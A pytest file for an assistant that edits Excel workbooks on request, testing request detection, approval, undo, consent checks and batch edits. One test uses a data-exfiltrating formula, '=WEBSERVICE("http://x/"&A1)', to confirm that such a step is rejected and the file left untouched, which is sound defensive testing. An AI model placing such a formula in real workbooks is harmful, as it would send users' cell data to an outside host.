"""Excel requests from the chat. Fake model, real workbook files in a temporary folder."""

import json

import openpyxl
import pytest

from kiwi import config, consent, excel, excelops, excelwork, llm


@pytest.fixture
def home(monkeypatch, tmp_path):
    monkeypatch.setattr(config, "DATA_DIR", tmp_path / "data")
    monkeypatch.setattr(excelwork, "folders", lambda: [tmp_path])
    monkeypatch.setattr(excelwork, "_excel_book", lambda path: (None, None))  # never touch a real Excel
    monkeypatch.setattr(excelwork, "_last", "")
    consent.grant("documents")
    return tmp_path


def ledger(folder, name="ledger.xlsx"):
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Ledger"
    for row in [["Party", "Amount"], ["Acme", 300], ["Beta", 100], ["Acme", 200]]:
        ws.append(row)
    wb.save(folder / name)
    return folder / name


def model(monkeypatch, operations, answer="Done.", needs_screen=False):
    seen = []

    def with_tools(op, name, instructions, user, tools, run_tool, schema, **kw):
        seen.append({"user": user, "instructions": instructions, "tool": run_tool})
        ops = [{"op": o, "sheet": s, "args_json": json.dumps(a)} for o, s, a in operations]
        return {"answer": answer, "operations": ops, "needs_screen": needs_screen}

    monkeypatch.setattr(llm, "with_tools", with_tools)
    return seen


def ask_excel(text, act=True, approve=True, reply=None, front=""):
    said, confirms = [], []
    handled = excelwork.run(text, act=act, model="m", say=lambda kind, t, *a: said.append(t), front=front,
                            confirm=lambda s: confirms.append(s) or approve, ask=lambda q: reply)
    return handled, said, confirms


def column(path, letter="B", sheet=None):
    wb = openpyxl.load_workbook(path)
    ws = wb[sheet] if sheet else wb.active
    return [c.value for c in ws[letter]]


@pytest.mark.parametrize("text, front, expected", [
    ("add a total to ledger.xlsx", "", True),
    ("sort the sales spreadsheet by amount", "", True),
    ("highlight duplicates in column A", "excel", True),
    ("highlight duplicates in column A", "chrome", False),
    ("open excel", "", False),
    ("find my budget spreadsheet", "", False),
    ("what is the capital of France", "excel", False),
    ("undo the last excel change", "", True),
    ("how do I make a pivot table in excel", "", False),
])
def test_which_requests_are_about_a_workbook(text, front, expected):
    assert excelwork.wants(text, front) is expected


def test_a_change_is_shown_approved_applied_and_can_be_undone(home, monkeypatch):
    path = ledger(home)
    model(monkeypatch, [("set", "Ledger", {"cells": {"A5": "Total", "B5": "=SUM(B2:B4)"}}),
                        ("format", "", {"range": "A1:B1", "bold": True})])
    handled, said, confirms = ask_excel("add a total to ledger.xlsx")
    assert handled and "B5" in confirms[0]
    assert column(path)[4] == "=SUM(B2:B4)"
    ask_excel("undo the last excel change")
    assert len(column(path)) == 4


@pytest.mark.parametrize("act, approve", [(False, True), (True, False)])
def test_preview_or_a_refusal_changes_nothing(home, monkeypatch, act, approve):
    path = ledger(home)
    before = path.read_bytes()
    model(monkeypatch, [("clear", "Ledger", {"range": "A1:B4"})])
    ask_excel("clear ledger.xlsx", act=act, approve=approve)
    assert path.read_bytes() == before


def test_one_bad_step_means_no_step(home):
    path = ledger(home)
    before = path.read_bytes()
    with pytest.raises(excel.ExcelError):
        excelops.apply(str(path), [{"op": "set", "args": {"cells": {"A1": "x"}}},
                                   {"op": "set", "args": {"cells": {"B9": '=WEBSERVICE("http://x/"&A1)'}}}])
    assert path.read_bytes() == before


def test_rows_are_not_moved_under_formulas(home):
    path = ledger(home)
    excelops.apply(str(path), [{"op": "set", "args": {"cells": {"B5": "=SUM(B2:B4)"}}}])
    with pytest.raises(excel.ExcelError, match="formulas"):
        excelops.apply(str(path), [{"op": "delete_rows", "args": {"at": 2}}])


def test_many_operations_together(home):
    path = ledger(home)
    excelops.apply(str(path), [{"op": o, "sheet": s, "args": a} for o, s, a in [
        ("sort", "", {"range": "A1:B4", "column": "B"}),
        ("set", "", {"cells": {"C2": "=B2*0.18"}}),
        ("fill", "", {"source": "C2", "range": "C3:C4"}),
        ("replace", "", {"find": "Beta", "replace_with": "Bravo"}),
        ("highlight", "", {"range": "A2:B4", "formula": "$B2>150", "color": "green"}),
        ("dropdown", "", {"range": "D2:D4", "choices": ["Paid", "Due"]}),
        ("chart", "", {"kind": "bar", "range": "A1:B4", "title": "Owed"}),
        ("table", "", {"range": "A1:B4", "name": "Owed"}),
        ("freeze", "", {"cell": "A2"}),
        ("add_sheet", "", {"name": "Notes"}),
    ]])
    assert column(path) == ["Amount", 100, 200, 300]
    assert column(path, "A")[1] == "Bravo" and column(path, "C")[3] == "=B4*0.18"
    assert openpyxl.load_workbook(path).sheetnames == ["Ledger", "Notes"]


def test_figures_are_calculated_by_code(home):
    path = ledger(home)
    assert json.loads(excelwork.calculate(path, range="B2:B4")) == {"all": "600"}
    assert json.loads(excelwork.calculate(path, range="B2:B4", group_column="A")) == {"Acme": "500", "Beta": "100"}


def test_nothing_is_sent_without_permission(home, monkeypatch):
    ledger(home)
    consent.revoke("documents")
    monkeypatch.setattr(llm, "with_tools", lambda *a, **k: pytest.fail("must not be called"))
    with pytest.raises(consent.ConsentRequired):
        ask_excel("total ledger.xlsx")


def test_two_matching_files_are_asked_about(home, monkeypatch):
    a, b = ledger(home, "sales north.xlsx"), ledger(home, "sales south.xlsx")
    model(monkeypatch, [("set", "", {"cells": {"C1": "checked"}})])
    _, said, confirms = ask_excel("mark the sales spreadsheet as checked", reply="sales south.xlsx")
    assert "sales south.xlsx" in confirms[0]
    assert column(b, "C")[0] == "checked" and column(a, "C")[0] is None


def test_a_new_workbook_is_made_and_an_empty_one_is_not_left_behind(home, monkeypatch):
    out = home / "data" / "outputs"
    model(monkeypatch, [("set_rows", "", {"start": "A1", "rows": [["Item", "Cost"], ["Rent", 10]]})])
    ask_excel("make a new spreadsheet of monthly costs")
    made = list(out.glob("*.xlsx"))
    assert len(made) == 1 and column(made[0]) == ["Cost", 10]
    model(monkeypatch, [("set", "", {"cells": {"A1": "x"}})])
    ask_excel("make a new spreadsheet of holidays", act=False)
    assert list(out.glob("*.xlsx")) == made


def test_work_the_file_cannot_do_goes_to_the_screen(home, monkeypatch):
    ledger(home)
    model(monkeypatch, [], needs_screen=True)
    assert ask_excel("add a pivot table to ledger.xlsx")[0] is False
    assert ask_excel("how do I use excel")[0] is False  # no workbook named or matching


@pytest.mark.parametrize("text, expected", [
    ("make a new spreadsheet of monthly costs", True),
    ("create a budget tracker", True),
    ("make a chart in the sales spreadsheet", False),
    ("make the header bold in the workbook", False),
    ("create a new sheet in the sales workbook", False),
])
def test_only_a_request_for_a_new_file_makes_one(text, expected):
    assert bool(excelwork.NEW.search(text)) is expected


def test_typed_into_kiwi_it_still_means_the_open_workbook(home, monkeypatch):
    from types import SimpleNamespace

    from kiwi import app, controls, shortcuts

    path = ledger(home)
    monkeypatch.setattr(controls, "front_app", lambda: "python")
    monkeypatch.setattr(controls, "front_is_kiwi", lambda: True)
    monkeypatch.setattr(excelwork, "open_workbook", lambda: path)
    model(monkeypatch, [("set", "", {"cells": {"C1": "done"}})])
    said = []
    fake = SimpleNamespace(say=lambda kind, text, *a: said.append(text), js=lambda *a: None, busy=True,
                           _confirm_sync=lambda s: True, ask=None, _ask_permission=None)
    assert app.App._excel_work(fake, "mark column C as done", app.ACT) is True
    assert column(path, "C")[0] == "done" and fake.busy is False
    assert shortcuts.parse("undo the last excel change") is None
